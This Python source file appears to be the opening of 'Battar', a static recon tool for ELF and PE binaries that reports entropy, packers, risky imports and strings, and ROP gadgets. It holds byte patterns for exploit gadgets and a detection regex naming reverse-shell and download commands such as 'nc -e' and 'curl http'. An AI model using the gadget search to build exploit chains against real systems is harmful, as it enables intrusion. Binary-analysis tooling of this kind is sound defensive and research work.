#!/usr/bin/env python3
"""
Battar — Quick static recon for ELF & PE (exe) binaries
file info + protections + functions/symbols/imports/exports
Usage: battar <path_to_binary> [--section NAME ...] [--all] [--limit N]

Part of Battar red-core toolkit
"""

import sys
import os
import re
import json
import math
import time
import threading
import io
import tempfile
import contextlib
import argparse
import platform
import subprocess
import shutil
from pathlib import Path
from collections import Counter
from datetime import datetime, timezone


# ───────────────────────── M2: dynamic-execution policy ─────────────────────
#
# Static analysis NEVER executes the analyzed target. The only path that may
# run target-derived code is an explicitly authorized dynamic-analysis step.
# Ordinary analysis cannot reach it; nothing here is a sandbox.

# Structured error hierarchy (M2). All are catchable; never mapped to a generic
# "unsupported format".
class BattaRError(Exception):
    """Base class for BattaR errors."""

class UnsupportedFormatError(BattaRError):
    """Input is not an ELF/PE BattaR can analyze."""

class MalformedBinaryError(BattaRError):
    """Input claims a format but its structure is corrupt."""

class MissingDependencyError(BattaRError):
    """A required parser/library is not installed."""

class AnalysisError(BattaRError):
    """A non-fatal analysis stage failed."""

class IntegrationError(BattaRError):
    """An optional external tool failed (static analysis continues)."""

class DynamicExecutionRefused(BattaRError):
    """Dynamic execution was requested but safety policy was not satisfied."""

class BattaRFileNotFound(BattaRError):
    """Input file does not exist."""

class BattaRPermissionError(BattaRError):
    """Reading the input was denied."""


# Explicit opt-in only. No environment-variable or legacy bypass exists.
_DYNAMIC_POLICY_VERSION = "m2.1"
_DYNAMIC_AUTHORIZED = False
DYNAMIC_EXECUTION_FLAG = "--allow-target-execution"


def _require_execution():
    """Hard backstop called immediately before ANY spawn of target-derived code."""
    if not _DYNAMIC_AUTHORIZED:
        raise DynamicExecutionRefused(
            "dynamic execution refused: explicit authorization "
            f"({DYNAMIC_EXECUTION_FLAG} + TTY confirmation + verified safe "
            "environment) is required; static analysis never runs the target"
        )


def _is_windows():
    return os.name == "nt" or platform.system().lower().startswith("win")


def _dynamic_permitted(args):
    """True only if the explicit flag was passed. Nothing else grants authorization."""
    return bool(getattr(args, "allow_target_execution", False))


def _confirm_dynamic_tty(message):
    """Interactive runs require a TTY 'yes'; non-interactive runs rely on the flag alone."""
    if not sys.stdin.isatty():
        return True  # non-interactive: explicit flag is sufficient (already checked)
    try:
        answer = input(f"  {message} [y/N] ").strip().lower()
    except Exception:
        return False
    return answer in ("y", "yes")


def _read_text_file(path):
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as handle:
            return handle.read()
    except Exception:
        return None


def _dynamic_environment_safe(work_dir=None, core_scan_dir=None):
    """Best-effort verification that dynamic execution can be constrained.

    Returns (safe: bool, reasons: list[str]). A temporary directory is NOT a
    sandbox; `sandboxed` is always False. This does not verify a real
    isolation boundary, so even on Linux it only checks that core dumps can't
    silently land somewhere unwritable and can't exfiltrate to a piped handler.

    On Windows, returns False: we cannot establish Linux-style resource
    limits + core-pattern + private-temp guarantees, so dynamic execution is
    refused. (See docs/security.)
    """
    reasons = []

    if _is_windows():
        reasons.append("Windows: cannot establish POSIX resource limits + "
                       "core-pattern handling; refusing dynamic execution")
        return False, reasons

    # --- Linux ---
    work_dir = work_dir or tempfile.gettempdir()
    core_scan_dir = core_scan_dir or work_dir

    # 1. working directory must exist + be writable. It need NOT itself be
    #    0700: we require a private `core_scan_dir` separately (below), and
    #    `find_offset_dynamic` runs inside its own `mkdtemp(..., 0700)`.
    try:
        os.stat(work_dir)
        if not os.access(work_dir, os.W_OK):
            reasons.append(f"working directory {work_dir!r} is not writable")
    except Exception as exc:
        reasons.append(f"cannot stat working directory {work_dir!r}: {exc}")

    # 2. core_pattern destination
    core_pattern = _read_text_file("/proc/sys/kernel/core_pattern")
    if core_pattern is None:
        reasons.append("cannot read /proc/sys/kernel/core_pattern; cannot establish core dump destination")
    else:
        pattern = core_pattern.strip()
        if pattern.startswith("|"):
            reasons.append(f"core_pattern pipes cores to a handler ({pattern!r}); cannot verify "
                           "no target-derived data is exfiltrated / no secondary process runs")
        elif pattern.startswith("/"):
            dest = pattern.split("%")[0].rsplit("/", 1)[0] or "/"
            if not os.path.isdir(dest):
                reasons.append(f"core_pattern writes to {dest!r} which is not an existing directory")
            elif not os.access(dest, os.W_OK):
                reasons.append(f"core_pattern destination {dest!r} is not writable; cannot establish safe core handling")
            elif not os.access(dest, os.X_OK):
                reasons.append(f"core_pattern destination {dest!r} is not traversable")
        else:
            # relative name -> cores land in the process CWD; require private `core_scan_dir`
            if mode_writable_private(core_scan_dir) is False:
                reasons.append("relative core_pattern writes cores into the working directory, which "
                               "is not verified private")

    # 3. resource limits (must be able to read + we set our own in execution)
    try:
        import resource

        for name in ("RLIMIT_CORE", "RLIMIT_FSIZE", "RLIMIT_CPU", "RLIMIT_AS", "RLIMIT_NOFILE"):
            try:
                soft, hard = resource.getrlimit(getattr(resource, name))
                _ = soft, hard
            except Exception as exc:
                reasons.append(f"cannot read {name}: {exc}")
    except ImportError:
        reasons.append("POSIX `resource` module unavailable; cannot enforce rlimits")

    safe = not reasons
    return safe, reasons


def mode_writable_private(path):
    """True if `path` exists, is writable, and has no group/other access."""
    try:
        st = os.stat(path)
        return os.access(path, os.W_OK) and not (st.st_mode & 0o077)
    except Exception:
        return False


def _record_execution(summary, **fields):
    """Append an explicit, auditable execution record (no secrets)."""
    record = {
        "requested": fields.pop("requested", True),
        "allowed": fields.pop("allowed", False),
        "performed": fields.pop("performed", False),
        "status": fields.pop("status", "not_requested"),
        "reason": fields.pop("reason", None),
        "command": [str(c) for c in fields.pop("command", [])],
        "cwd": fields.pop("cwd", None),
        "authorized_by": fields.pop("authorized_by", None),
        "ttl_confirmation": fields.pop("ttl_confirmation", False),
        "pid": fields.pop("pid", None),
        "returncode": fields.pop("returncode", None),
        "timed_out": fields.pop("timed_out", False),
        "duration_seconds": fields.pop("duration_seconds", None),
        "created_files": fields.pop("created_files", []),
        "cleaned_up": fields.pop("cleaned_up", False),
        "sandboxed": False,  # never claim isolation
        "policy_version": _DYNAMIC_POLICY_VERSION,
    }
    record.update(fields)
    if summary is not None:
        summary.setdefault("execution_records", []).append(record)
    return record


class C:
    RESET = "\033[0m"
    BOLD = "\033[1m"
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    CYAN = "\033[96m"
    GRAY = "\033[97m"
    MAGENTA = "\033[95m"
    BLOOD_RED = "\033[38;5;88m"   # dark, "bloody" red
    DARK_BLUE = "\033[38;5;18m"   # deep dark blue


# Default number of rows shown per listing section before truncation
DEFAULT_LIMIT = 40

# Section names usable with --section
ALL_SECTIONS = [
    "build", "packer", "entropy", "functions", "symbols", "plt", "got",
    "sections", "imports", "exports", "strings", "interesting", "dangerous",
    "exploit", "gadgets",
]

# ROP gadgets as raw byte sequences. Any address where these exact bytes occur
# is a usable gadget when jumped to directly — the byte stream doesn't need to
# be "aligned" with how the original compiler disassembled it, since the CPU
# just executes from wherever it's told to. That's the whole basis of ROP, so
# a plain byte search is correct here (no disassembler needed).
GADGET_PATTERNS_64 = [
    ("pop rdi; ret", b"\x5f\xc3"),
    ("pop rsi; ret", b"\x5e\xc3"),
    ("pop rdx; ret", b"\x5a\xc3"),
    ("pop rcx; ret", b"\x59\xc3"),
    ("pop rbx; ret", b"\x5b\xc3"),
    ("pop rbp; ret", b"\x5d\xc3"),
    ("pop rax; ret", b"\x58\xc3"),
    ("pop rsp; ret", b"\x5c\xc3"),
    ("pop r8; ret", b"\x41\x58\xc3"),
    ("pop r9; ret", b"\x41\x59\xc3"),
    ("pop r10; ret", b"\x41\x5a\xc3"),
    ("pop r12; ret", b"\x41\x5c\xc3"),
    ("pop r13; ret", b"\x41\x5d\xc3"),
    ("pop r14; ret", b"\x41\x5e\xc3"),
    ("pop r15; ret", b"\x41\x5f\xc3"),
    # Combined multi-register gadgets — when present these shorten a chain
    # a lot (one address instead of stitching several 2-instruction gadgets).
    ("pop rdi; pop rsi; pop rdx; pop r10; ret", b"\x5f\x5e\x5a\x41\x5a\xc3"),
    ("pop rdi; pop rsi; pop rdx; ret", b"\x5f\x5e\x5a\xc3"),
    ("pop rsi; pop rdx; ret", b"\x5e\x5a\xc3"),
    ("pop rax; pop rdi; ret", b"\x58\x5f\xc3"),
    ("pop rbx; pop r12; ret", b"\x5b\x41\x5c\xc3"),
    ("pop rsi; pop r15; ret", b"\x5e\x41\x5f\xc3"),
    ("pop rdi; pop rsi; ret", b"\x5f\x5e\xc3"),
    ("pop rdi; pop rbp; ret", b"\x5f\x5d\xc3"),
    # Stack pivots / cleanup — useful for chaining past leftover args
    ("add rsp, 8; ret", b"\x48\x83\xc4\x08\xc3"),
    ("add rsp, 0x10; ret", b"\x48\x83\xc4\x10\xc3"),
    ("leave; ret", b"\xc9\xc3"),
    ("xor eax, eax; ret", b"\x31\xc0\xc3"),
    ("syscall; ret", b"\x0f\x05\xc3"),
    ("syscall", b"\x0f\x05"),
    ("ret", b"\xc3"),
]

GADGET_PATTERNS_32 = [
    ("pop eax; ret", b"\x58\xc3"),
    ("pop ebx; ret", b"\x5b\xc3"),
    ("pop ecx; ret", b"\x59\xc3"),
    ("pop edx; ret", b"\x5a\xc3"),
    ("pop esi; ret", b"\x5e\xc3"),
    ("pop edi; ret", b"\x5f\xc3"),
    ("pop ebp; ret", b"\x5d\xc3"),
    # Combined multi-register gadgets for shorter chains (e.g. int 0x80 setup)
    ("pop edx; pop ecx; pop ebx; ret", b"\x5a\x59\x5b\xc3"),
    ("pop ecx; pop edx; pop ebx; ret", b"\x59\x5a\x5b\xc3"),
    ("pop eax; pop ebx; ret", b"\x58\x5b\xc3"),
    ("pop ebx; pop esi; pop edi; ret", b"\x5b\x5e\x5f\xc3"),
    ("leave; ret", b"\xc9\xc3"),
    ("int 0x80; ret", b"\xcd\x80\xc3"),
    ("int 0x80", b"\xcd\x80"),
    ("ret", b"\xc3"),
]

# Risky function names -> (severity, why it's risky). Matched case-insensitively.
DANGEROUS_FUNCS = {
    # Unix / libc
    "gets": ("CRITICAL", "No bounds checking at all — classic unbounded buffer overflow vector."),
    "strcpy": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "strcat": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "sprintf": ("HIGH", "No bounds checking on formatted output — buffer overflow risk."),
    "vsprintf": ("HIGH", "Same overflow risk as sprintf with a va_list argument."),
    "scanf": ("MEDIUM", "%s with no width limit can overflow the destination buffer."),
    "sscanf": ("MEDIUM", "Same risk as scanf when parsing untrusted input."),
    "system": ("HIGH", "Executes a shell command — command injection risk if input is attacker-controlled."),
    "popen": ("HIGH", "Spawns a shell — command injection risk."),
    "execve": ("MEDIUM", "Executes another program — check how argv/envp are built."),
    "execl": ("MEDIUM", "Executes another program — check how the args are built."),
    "execlp": ("MEDIUM", "Executes another program — check how the args are built."),
    "execv": ("MEDIUM", "Executes another program — check how argv is built."),
    "execvp": ("MEDIUM", "Executes another program — check how argv is built."),
    "memcpy": ("LOW", "Bounded copy, but a wrong/unchecked length argument can still overflow."),
    "strncpy": ("LOW", "Bounded, but doesn't guarantee null-termination — check usage."),
    "alloca": ("MEDIUM", "Stack allocation with attacker-controlled size can blow the stack."),
    "printf": ("LOW", "If the format string is attacker-controlled → format string vulnerability."),
    "fprintf": ("LOW", "Same format-string risk as printf."),
    "syslog": ("LOW", "Format-string risk if the fmt argument is attacker-controlled."),
    "strtok": ("LOW", "Not thread-safe and has subtle shared-state bugs."),
    "realpath": ("LOW", "Older glibc versions could overflow a fixed-size buffer without a size arg."),
    # Windows / WinAPI
    "strcpya": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "strcpyw": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "lstrcpya": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "lstrcpyw": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "lstrcata": ("HIGH", "No bounds checking — can overflow the destination buffer."),
    "wsprintfa": ("HIGH", "No bounds checking on formatted output — buffer overflow risk."),
    "wsprintfw": ("HIGH", "No bounds checking on formatted output — buffer overflow risk."),
    "winexec": ("HIGH", "Executes a command line — command injection risk if input is attacker-controlled."),
    "shellexecutea": ("MEDIUM", "Launches a program/document — check how the path/args are built."),
    "shellexecutew": ("MEDIUM", "Launches a program/document — check how the path/args are built."),
    "createprocessa": ("MEDIUM", "Spawns a new process — check how the command line is built."),
    "createprocessw": ("MEDIUM", "Spawns a new process — check how the command line is built."),
    "virtualalloc": ("MEDIUM", "Allocates executable memory — common in shellcode loaders/injectors."),
    "writeprocessmemory": ("MEDIUM", "Writes into another process's memory — common in code-injection techniques."),
    "createremotethread": ("HIGH", "Runs code inside another process — classic process-injection primitive."),
    "loadlibrarya": ("LOW", "Dynamically loads a DLL — with GetProcAddress this can hide imports from static analysis."),
    "loadlibraryw": ("LOW", "Dynamically loads a DLL — with GetProcAddress this can hide imports from static analysis."),
    "getprocaddress": ("LOW", "Resolves function addresses at runtime — often used to evade static import analysis."),
}

# Section-name signatures for common packers/protectors
KNOWN_PACKER_SECTIONS = {
    "UPX0": "UPX", "UPX1": "UPX", "UPX2": "UPX", ".UPX0": "UPX", ".UPX1": "UPX",
    ".ASPACK": "ASPack", ".ADATA": "ASPack",
    ".PETITE": "Petite",
    ".THEMIDA": "Themida", ".TMDATA": "Themida", ".TMTHDR": "Themida",
    ".VMP0": "VMProtect", ".VMP1": "VMProtect", ".VMP2": "VMProtect",
    ".ENIGMA1": "Enigma Protector", ".ENIGMA2": "Enigma Protector",
    ".NSP0": "NsPack", ".NSP1": "NsPack", ".NSP2": "NsPack",
    ".MPRESS1": "MPRESS", ".MPRESS2": "MPRESS",
    "!EPACK": "EPack",
    ".PECOMPACT2": "PECompact",
    ".PACKED": "Generic packer",
}

# Section names that look "nonstandard" but are normal output of common
# toolchains (Go, Rust, MSVC extras) — excluded from the "unusual section
# name" signal so we don't flag every Go/Rust binary as packed.
BENIGN_NONSTANDARD_SECTIONS = {
    ".gopclntab", ".noptrdata", ".itablink", ".typelink", ".go.buildinfo",
    ".data.rel.ro", ".rustc", ".debug_gdb_scripts",
    ".didat", ".crt", ".gfids", ".00cfg", ".voltbl",
}

# Ordinary section names for either format — anything outside this set AND
# outside BENIGN_NONSTANDARD_SECTIONS AND not a KNOWN_PACKER_SECTIONS hit
# counts toward the "nonstandard section name ratio" signal.
STANDARD_SECTION_NAMES = {
    ".text", ".data", ".rdata", ".rsrc", ".reloc", ".idata", ".edata",
    ".pdata", ".xdata", ".tls", ".bss", ".init", ".fini", ".plt", ".got",
    ".got.plt", ".dynamic", ".dynsym", ".dynstr", ".rodata", ".symtab",
    ".strtab", ".shstrtab", ".comment", ".note", ".interp", ".eh_frame",
    ".eh_frame_hdr", ".init_array", ".fini_array", ".hash", ".gnu.hash",
    ".gnu.version", ".gnu.version_r", ".rela.dyn", ".rela.plt",
}

# Best-effort, non-exhaustive entry-point byte signatures for a handful of
# widely-documented packer decompression stubs (PEiD-style). This is a small
# fallback for when a real signature engine (diec/PEiD/YARA) isn't on the
# $PATH — it will miss custom/renamed/newer packer builds. Patterns are
# regexes over raw bytes read at the file offset of the entry point.
ENTRY_POINT_SIGNATURES = [
    ("UPX", re.compile(rb"\x60\xbe.{4}\x8d\xbe.{4}\x57", re.DOTALL)),          # pushad; mov esi,imm32; lea edi,[esi+imm32]; push edi
    ("ASPack", re.compile(rb"\x60\xe8\x00{3}\x00", re.DOTALL)),                 # pushad; call $+5
    ("PECompact", re.compile(rb"\xb8.{4}\x50\x64\xff\x35", re.DOTALL)),         # mov eax,imm32; push eax; push fs:[0]
    ("Generic packed stub (pushad+popad pattern)", re.compile(rb"\x60.{0,24}\x61", re.DOTALL)),
]

# Classic minimal import set of a runtime self-unpacking stub. A binary whose
# *entire* import table is a small subset of this is a strong packer signal —
# much more reliable than a bare "few imports" count (which false-positives
# on .NET/CLR binaries that legitimately import only _CorExeMain).
UNPACKER_STUB_IMPORTS = {
    "LoadLibraryA", "LoadLibraryW", "LoadLibraryExA", "LoadLibraryExW",
    "GetProcAddress", "VirtualAlloc", "VirtualAllocEx", "VirtualProtect",
    "VirtualFree", "ExitProcess", "GetModuleHandleA", "GetModuleHandleW",
}

# Standard PE resource type IDs where high entropy is *expected and normal*
# (compressed image formats), so they shouldn't count toward "suspicious
# packed resource" — as opposed to e.g. RT_RCDATA blobs, which are unusual
# to see at 8.0/8.0 entropy.
RESOURCE_TYPE_NAMES = {
    1: "RT_CURSOR", 2: "RT_BITMAP", 3: "RT_ICON", 4: "RT_MENU",
    5: "RT_DIALOG", 6: "RT_STRING", 7: "RT_FONTDIR", 8: "RT_FONT",
    9: "RT_ACCELERATOR", 10: "RT_RCDATA", 11: "RT_MESSAGETABLE",
    12: "RT_GROUP_CURSOR", 14: "RT_GROUP_ICON", 16: "RT_VERSION",
    17: "RT_DLGINCLUDE", 19: "RT_PLUGPLAY", 20: "RT_VXD",
    21: "RT_ANICURSOR", 22: "RT_ANIICON", 23: "RT_HTML", 24: "RT_MANIFEST",
}
RESOURCE_TYPES_HIGH_ENTROPY_NORMAL = {1, 2, 3, 12, 14, 21, 22}  # icon/cursor/bitmap families

# (tag, compiled regex) checked in order against every extracted string.
# Order matters: more specific / higher-severity categories are checked first
# so a string matching several patterns gets the most security-relevant tag.
# The broad catch-alls (BASE64_BLOB, HEX_BLOB) are checked last since almost
# anything long enough can look like them.
INTERESTING_PATTERNS = [
    ("PRIVATE_KEY", re.compile(r"-----BEGIN (RSA |EC |DSA |OPENSSH |ENCRYPTED )?PRIVATE KEY-----")),
    ("AWS_KEY", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("JWT", re.compile(r"\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b")),
    ("CRYPTO_WALLET", re.compile(r"\b(0x[a-fA-F0-9]{40}|[13][a-km-zA-HJ-NP-Z1-9]{25,34}|bc1[a-z0-9]{25,39})\b")),
    ("CREDENTIAL", re.compile(r"(?i)\b(password|passwd|pwd|api[_-]?key|secret|token|auth)\b\s*[:=]")),
    ("SHELL_CMD", re.compile(r"(?i)(powershell(\.exe)?\s+-enc|cmd\.exe\s*/c|/bin/(sh|bash)\s+-c|"
                              r"wget\s+https?://|curl\s+https?://|nc\s+-e|certutil\s+-decode|rundll32)")),
    ("SQL_QUERY", re.compile(r"(?i)\b(select\s+.+\s+from|insert\s+into|update\s+.+\s+set|"
                              r"delete\s+from|drop\s+table|union\s+select)\b")),
    ("FORMAT_STR", re.compile(r"%n|%s.{0,4}%s.{0,4}%s")),
    ("REGISTRY_KEY", re.compile(r"HKEY_(LOCAL_MACHINE|CURRENT_USER|CLASSES_ROOT|USERS|CURRENT_CONFIG)")),
    ("GUID", re.compile(r"\b[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\b")),
    ("USER_AGENT", re.compile(r"Mozilla/5\.0|User-Agent:")),
    ("URL", re.compile(r"https?://[^\s'\"<>]{4,}")),
    ("EMAIL", re.compile(r"[\w.+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\b")),
    ("IP_PORT", re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}:\d{1,5}\b")),
    ("IP", re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")),
    ("WIN_PATH", re.compile(r"[A-Za-z]:\\[^\s\"']{2,}")),
    ("UNIX_PATH", re.compile(r"/(?:usr|etc|home|tmp|var|bin|sbin|lib|opt|root)/[^\s\"']*")),
    ("HEX_BLOB", re.compile(r"\b[0-9a-fA-F]{32,}\b")),
    ("BASE64_BLOB", re.compile(r"(?=[A-Za-z0-9+/]*[A-Za-z])(?=[A-Za-z0-9+/]*\d)[A-Za-z0-9+/]{40,}={0,2}")),
]


def _clear_screen():
    print("\033[2J\033[H", end="")


def _sword_animation():
    """A quick sword-draw-and-slash animation played once before the logo
    settles. Purely cosmetic — skipped automatically on non-interactive
    output (e.g. piped to a file) since there's no point animating there."""
    if not sys.stdout.isatty():
        return

    frames = [
        r"""



                                                        ⚔""",
        r"""


                                              ⚔
                                             ╱""",
        r"""

                                    ⚔
                                   ╱
                              ────╱""",
        r"""
                          ⚔
                         ╱
                    ────╱
                   ╱
              ▄▄▄▄╱
             ▀▀▀▀""",
        r"""

   ═══════════════════════════════════════════════════►""",
        r"""

 ▓▒░═══════════════════════════════════════════════════░▒▓""",
    ]

    lines_printed = 0
    try:
        for frame in frames:
            block = f"{C.BOLD}{C.BLOOD_RED}{frame}{C.RESET}\n"
            if lines_printed:
                sys.stdout.write(f"\033[{lines_printed}A\033[J")
            sys.stdout.write(block)
            sys.stdout.flush()
            lines_printed = block.count("\n")
            time.sleep(0.09)
        if lines_printed:
            sys.stdout.write(f"\033[{lines_printed}A\033[J")
            sys.stdout.flush()
    except Exception:
        # never let a cosmetic animation crash the actual tool
        pass


class _CuttingAnimation:
    """A small in-place looping sword animation that plays on the REAL
    terminal (bypassing any stdout redirect) for as long as recon is
    actually running, then stops cleanly once the work is done."""

    FRAMES = [
        r"""  ⚔╲
   ╲
    ╲""",
        r"""   ⚔
  ╱ ╲""",
        r"""  ╱⚔
 ╱""",
        r"""  ✦⚡✦""",
    ]

    def __init__(self, label, real_stream=None):
        self.label = label
        self.stream = real_stream or sys.stdout
        self._stop = threading.Event()
        self._thread = None
        self._lines_printed = 0

    def _write(self, text):
        try:
            self.stream.write(text)
            self.stream.flush()
        except Exception:
            pass

    def _render(self, frame):
        block = f"{C.BOLD}{C.BLOOD_RED}{frame}{C.RESET}\n{C.GRAY}⚔ cutting through {self.label}...{C.RESET}\n"
        if self._lines_printed:
            self._write(f"\033[{self._lines_printed}A\033[J")
        self._write(block)
        self._lines_printed = block.count("\n")

    def _run(self):
        if not self.stream.isatty():
            return
        i = 0
        try:
            while not self._stop.is_set():
                self._render(self.FRAMES[i % len(self.FRAMES)])
                i += 1
                self._stop.wait(0.12)
        except Exception:
            pass

    def start(self):
        if not self.stream.isatty():
            return
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def stop(self):
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=1)
        if self._lines_printed:
            self._write(f"\033[{self._lines_printed}A\033[J")


def intro_banner():
    _sword_animation()

    art = r"""
██████╗  █████╗ ████████╗████████╗ █████╗ ██████╗
██╔══██╗██╔══██╗╚══██╔══╝╚══██╔══╝██╔══██╗██╔══██╗
██████╔╝███████║   ██║      ██║   ███████║██████╔╝
██╔══██╗██╔══██║   ██║      ██║   ██╔══██║██╔══██╗
██████╔╝██║  ██║   ██║      ██║   ██║  ██║██║  ██║
╚═════╝ ╚═╝  ╚═╝   ╚═╝      ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝
""".rstrip("\n")

    print(f"{C.BOLD}{C.BLOOD_RED}{art}{C.RESET}")
    subtitle = "Battar — بتّار — red-core toolkit"
    width = max(len(l) for l in art.split("\n"))
    pad = max(0, (width - len(subtitle)) // 2)
    print(f"{' ' * pad}{C.BOLD}{C.GRAY}{subtitle}{C.RESET}\n")


def banner(text):
    width = 70
    print(f"\n{C.BOLD}{C.CYAN}{'═' * width}{C.RESET}")
    print(f"{C.BOLD}{C.CYAN} {text}{C.RESET}")
    print(f"{C.BOLD}{C.CYAN}{'═' * width}{C.RESET}")


def kv(key, value, color=C.RESET, key_width=22):
    print(f"  {C.BOLD}{C.GRAY}{key:<{key_width}}{C.RESET}{C.BOLD}{color}{value}{C.RESET}")


def note(text):
    print(f"  {C.BOLD}{C.GRAY}   └─ {text}{C.RESET}")


def remaining_note(remaining, limit):
    print(f"  {C.BOLD}{C.YELLOW}... {remaining} more not shown "
          f"(showing first {limit} — use --all to show everything, "
          f"or --limit N to change this){C.RESET}")


def shannon_entropy(data):
    """Shannon entropy in bits/byte (0.0 = uniform/empty, 8.0 = fully random)."""
    if not data:
        return 0.0
    counts = Counter(data)
    length = len(data)
    return -sum((c / length) * math.log2(c / length) for c in counts.values())


def sliding_window_entropy(data, block_size=256):
    """Block-based entropy scan. Returns (max_block_entropy, offset_of_max)
    so a small encrypted/compressed stub hidden inside an otherwise normal
    (low-average-entropy) section still gets caught — a whole-section
    average can dilute a small hot spot down below any threshold."""
    if not data:
        return 0.0, 0
    best_val, best_off = 0.0, 0
    for off in range(0, len(data), block_size):
        block = data[off:off + block_size]
        if len(block) < 32:  # too small to give a meaningful entropy reading
            continue
        val = shannon_entropy(block)
        if val > best_val:
            best_val, best_off = val, off
    return best_val, best_off


def chi_square_stat(data):
    """Chi-square goodness-of-fit of the byte distribution against a
    uniform distribution (256 buckets, 255 degrees of freedom). Used
    alongside Shannon entropy, not instead of it: two buffers can both
    read ~8.0/8.0 entropy while having very different chi-square values —
    true encrypted/already-compressed-then-encrypted data lands close to
    the expected value for genuine randomness (~255 ± ~23), while plain
    single-pass compression (deflate/LZMA output, or a compressed image)
    tends to read noticeably higher due to residual header/Huffman
    structure that Shannon entropy alone doesn't capture."""
    if not data:
        return 0.0
    length = len(data)
    counts = Counter(data)
    expected = length / 256.0
    return sum(((counts.get(b, 0) - expected) ** 2) / expected for b in range(256))


def randomness_class(entropy, chi):
    """Coarse label distinguishing 'looks encrypted/random' from 'looks
    like compressed-but-structured data' at high entropy. Only meaningful
    when entropy is already high (>=7.2) — at lower entropy this doesn't
    apply and callers shouldn't use the label."""
    if entropy < 7.2:
        return None
    # Expected chi-square for a uniform 256-bucket distribution: mean 255,
    # std-dev sqrt(2*255) ~= 22.6. Comfortably within ~3 std-devs of that
    # reads as "statistically uniform" (encryption-like); well above it
    # reads as "high entropy but still structured" (compression-like).
    return "encrypted/random-like" if chi <= 255 + 3 * 22.6 else "compressed/structured"


def entropy_bar(value, width=24):
    """Render a colored block-bar for an entropy value out of 8.0."""
    filled = max(0, min(width, round((value / 8.0) * width)))
    color = C.RED if value >= 7.2 else (C.YELLOW if value >= 6.5 else C.GREEN)
    bar = "█" * filled + "░" * (width - filled)
    return f"{C.BOLD}{color}[{bar}]{C.RESET}"


SEV_COLOR = {"CRITICAL": C.RED, "HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.RESET}


def badge(sev):
    """A small bracketed, colored severity badge, e.g. [CRITICAL]."""
    color = SEV_COLOR.get(sev, C.RESET)
    return f"{C.BOLD}{color}[{sev}]{C.RESET}"


def show_entropy(overall, section_entropies, args, summary=None):
    banner("ENTROPY")

    color = C.RED if overall >= 7.2 else (C.YELLOW if overall >= 6.5 else C.GREEN)
    print(f"  {C.BOLD}{C.GRAY}{'Overall file entropy':<24}{C.RESET}{entropy_bar(overall)} "
          f"{C.BOLD}{color}{overall:.2f} / 8.00{C.RESET}")
    if overall >= 7.2:
        note("Very high overall entropy — the binary may be packed, compressed, or encrypted")
    elif overall >= 6.5:
        note("Moderately high — worth checking the individual sections below")
    else:
        note("Normal range for an unpacked binary with typical code/data/strings")

    if summary is not None:
        summary["entropy"] = overall

    if section_entropies:
        rows = sorted(section_entropies.items(), key=lambda x: x[1], reverse=True)
        total = len(rows)
        shown = rows if args.all else rows[:args.limit]
        name_width = max(20, max((len(n) for n, _ in rows), default=0) + 2)
        print(f"\n  {C.BOLD}{'Section':<{name_width}}{'Entropy':<10}{'Visual'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * (name_width + 40)}{C.RESET}")
        for name, val in shown:
            row_color = C.RED if val >= 7.2 else (C.YELLOW if val >= 6.5 else C.RESET)
            flag = "  <- possibly packed/encrypted" if val >= 7.2 else ""
            print(f"  {name:<{name_width}}{C.BOLD}{row_color}{val:<10.2f}{C.RESET}"
                  f"{entropy_bar(val, width=16)}{row_color}{flag}{C.RESET}")
        if not args.all and total > args.limit:
            remaining_note(total - args.limit, args.limit)


_DIEC_LINE = re.compile(r"^\s*([A-Za-z][A-Za-z0-9 /]*?)\s*:\s*(.+?)\s*$")


def run_diec(path, timeout=20):
    """Best-effort call to Detect It Easy's CLI (`diec`), if installed on
    $PATH. This is a GLOBAL detection layer — used for both ELF and PE —
    and takes priority over our own heuristics when it returns something,
    since a real signature database beats guessing from entropy/section
    names alone. Never fatal: any failure (not installed, timeout, unknown
    output) just means the caller falls back to the heuristic path.
    Returns None on failure, else a dict like:
        {"format": "PE32", "linker": "Microsoft Linker(8.0)",
         "libraries": ["Newton Json", ".NET Framework(CLR 2.0.50727)"],
         "protector": "Confuser(1.X)", "packer": None, "raw": "<full output>"}
    """
    exe = shutil.which("diec") or shutil.which("die")
    if not exe:
        return None
    try:
        # -i/--info forces diec to include the compiler/linker/protector/packer
        # breakdown; without it, some diec builds only print the bare file
        # format line (e.g. just "PE32") and skip everything else.
        proc = subprocess.run([exe, "-i", path], capture_output=True, text=True, timeout=timeout)
    except Exception:
        return None
    out = proc.stdout.strip()
    if not out:
        return None

    result = {"format": None, "linker": None, "libraries": [], "protector": None,
              "packer": None, "compiler": None, "raw": out}
    lines = out.splitlines()
    if lines:
        result["format"] = lines[0].strip()
    for line in lines[1:]:
        m = _DIEC_LINE.match(line)
        if not m:
            continue
        key, value = m.group(1).strip().lower(), m.group(2).strip()
        if key == "library":
            result["libraries"].append(value)
        elif key == "linker":
            result["linker"] = value
        elif key == "protector":
            result["protector"] = value
        elif key == "packer":
            result["packer"] = value
        elif key == "compiler":
            result["compiler"] = value
    return result


def diec_is_dotnet(diec_result):
    if not diec_result:
        return False
    libs = " ".join(diec_result.get("libraries") or []).lower()
    return ".net" in libs or "mono" in libs


def diec_display_name(diec_result):
    """The single most useful name to show from a diec result — prefer a
    protector, then a packer, else None (meaning diec ran but found neither,
    e.g. a plain unprotected binary)."""
    if not diec_result:
        return None
    return diec_result.get("protector") or diec_result.get("packer") or None


